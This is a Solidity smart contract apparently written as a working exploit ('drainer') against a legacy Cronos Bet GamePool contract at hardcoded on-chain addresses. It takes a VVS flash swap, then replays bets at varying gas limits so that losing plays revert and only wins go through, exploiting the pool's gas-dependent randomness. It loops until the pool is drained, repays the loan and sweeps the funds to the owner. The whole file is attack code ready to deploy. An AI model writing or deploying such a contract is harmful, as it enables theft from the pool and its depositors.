// SPDX-License-Identifier: MIT
// EX-182 Cronos Bet legacy GamePool gas-dependent RNG drainer.
// Read-only package: run.sh defaults to a local fork dry-run; broadcast requires
// explicit CONFIRM_BROADCAST=YES_EX182_CRONOS and PRIVATE_KEY from env.
pragma solidity ^0.8.24;

interface IERC20C {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IWCRO is IERC20C {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IVVSPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}
interface ILegacyGamePool {
    function playGame(address game, uint256 amount, bytes calldata data) external payable returns (uint256);
}

contract CronosBetDrainer {
    address constant P1 = 0x1C5759dAc17e8ebac77a43dBBBF1D5BeF476B78b;
    address constant GAME = 0xFde47E023BfB76C2cdE4e732Cab4466743C86b5e;
    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    IVVSPair constant PAIR = IVVSPair(0xbf62c67eA509E86F07c8c69d0286C0636C50270b);

    uint256 public constant FLASH_BORROW = 1 ether;               // 1 CRO from VVS WCRO/VVS pair
    uint256 public constant REPAY = 1_003_009_027_081_243_732;     // ceil(1e18*1000/997), 0.30% VVS fee
    uint256 public constant MAX_LOOP = 200;

    address payable public immutable owner;
    bool public executed;
    uint256 public attempts;
    uint256 public wins;
    uint256 public gamesPlayed;
    uint256 public poolBefore;
    uint256 public poolAfter;
    uint256 public profitAfterRepay;

    event Step(uint256 indexed n, uint256 poolBalance, uint256 amount, uint256 attempts, uint256 wins);

    constructor() {
        owner = payable(msg.sender);
    }

    /// @notice Atomic full drain funded by a 1 CRO VVS flash swap.
    /// The flash loan is repaid from the first winning play; no initial CRO float is required.
    function drain() external {
        require(msg.sender == owner, "owner");
        require(!executed, "executed");
        require(P1.balance > 1 ether, "pool low");
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        require(r0 > 0 && r1 > FLASH_BORROW + 1 ether, "vvs liq");
        executed = true;
        poolBefore = P1.balance;
        PAIR.swap(0, FLASH_BORROW, address(this), hex"01");
        poolAfter = P1.balance;
        profitAfterRepay = address(this).balance;
    }

    /// @dev VVS pair flash-swap callback (VVS uses vvsCall).
    function vvsCall(address sender, uint256 amount0, uint256 amount1, bytes calldata) external {
        require(msg.sender == address(PAIR) && sender == address(this), "auth");
        require(amount0 == 0 && amount1 == FLASH_BORROW, "amt");
        IWCRO(WCRO).withdraw(amount1); // 1 CRO working float

        for (uint256 i = 0; i < MAX_LOOP; i++) {
            uint256 B = P1.balance;
            if (B <= 0.95 ether) break;
            uint256 x;
            if (B >= 18.5 ether) {
                x = 1 ether; // maxBet 1 CRO and 1.95 <= 10%*(B+1)
            } else if (B > 0.9505 ether) {
                x = (B * 100) / 1850; // ~B/18.5 keeps 1.95x payout inside 10% cap
                if (x > 1 ether) x = 1 ether;
                if (B + x <= 1 ether) x = 1 ether - B + 1e12;
            } else {
                x = 1 ether - B + 1e12; // cross minPoolBalance=1 CRO with minimum wager
            }
            if (x < 0.01 ether) x = 0.01 ether;
            if (x > 1 ether) x = 1 ether;
            require(address(this).balance >= x, "float");
            require(_attack(x), "no win");
            emit Step(i, P1.balance, x, attempts, wins);
        }

        // Repay the VVS flash swap in WCRO. Overpay nothing.
        require(address(this).balance >= REPAY, "repay");
        IWCRO(WCRO).deposit{value: REPAY}();
        require(IERC20C(WCRO).transfer(address(PAIR), REPAY), "transfer");
    }

    function _attack(uint256 amount) internal returns (bool) {
        for (uint256 g = 120000; g <= 500000; g += 2000) {
            attempts++;
            try this.tryPlay{value: amount}(g, amount) returns (bool ok) {
                if (ok) {
                    wins++;
                    gamesPlayed++;
                    return true;
                }
            } catch {}
        }
        return false;
    }

    /// @dev Called by this contract only. A loss reverts the sub-call and unwinds the wager.
    function tryPlay(uint256 gasG, uint256 amount) external payable returns (bool) {
        require(msg.sender == address(this), "self");
        uint256 b0 = address(this).balance;
        (bool ok,) = P1.call{value: amount, gas: gasG}(
            abi.encodeWithSignature(
                "playGame(address,uint256,bytes)",
                GAME,
                amount,
                abi.encode(uint256(0))
            )
        );
        if (!ok) revert("call failed");
        if (address(this).balance <= b0) revert("lost");
        return true;
    }

    /// @notice Sweep drained CRO to owner.
    function sweep() external {
        require(msg.sender == owner, "owner");
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "sweep");
    }

    receive() external payable {}
}
